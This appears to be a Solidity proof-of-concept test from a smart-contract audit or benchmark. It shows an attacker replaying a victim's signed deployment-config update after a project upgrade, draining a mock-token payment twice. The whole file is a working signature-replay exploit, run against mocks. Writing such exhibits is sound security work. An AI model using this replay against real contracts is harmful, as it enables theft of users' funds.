// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_420_L11_r1 is ExhibitHarness {
    uint256 private constant COST = 100e18;
    uint256 private constant VICTIM_PK = 0xA11CE;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(VICTIM_PK);
        address attacker = address(0xBEEF);
        address worker = address(0x1234);

        _configurePayments();

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("exploit-project-replay");
        bytes32 requestID = _createVictimAgent(victim, pid);
        _pickupRequest(worker, pid, requestID);

        string memory updatedConfig = "updated-config-v1";
        bytes memory sig = _signUpdate(victim, pid, updatedConfig);

        uint256 balBefore = mockToken.balanceOf(victim);

        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, updatedConfig, sig
        );

        // State transition after the signed update; the stale signature must not remain usable.
        vm.prank(victim);
        blueprint.upgradeProject(pid);

        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(
            address(mockToken), pid, requestID, updatedConfig, sig
        );

        assertEq(
            mockToken.balanceOf(victim),
            balBefore - 2 * COST,
            "victim was not charged twice by replayed signature"
        );
    }

    function _configurePayments() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), COST);
    }

    function _createVictimAgent(address victim, bytes32 pid) private returns (bytes32 requestID) {
        vm.prank(victim);
        requestID = blueprint.createAgentWithToken(
            pid,
            "base64-proposal",
            address(0),
            "server-url",
            address(mockToken)
        );
    }

    function _pickupRequest(address worker, bytes32 pid, bytes32 requestID) private {
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);
    }

    function _signUpdate(address victim, bytes32 pid, string memory updatedConfig)
        private
        view
        returns (bytes memory sig)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(
            pid, updatedConfig, "app.crestal.network"
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        sig = abi.encodePacked(r, s, v);
        require(vm.addr(VICTIM_PK) == victim, "bad victim");
    }
}
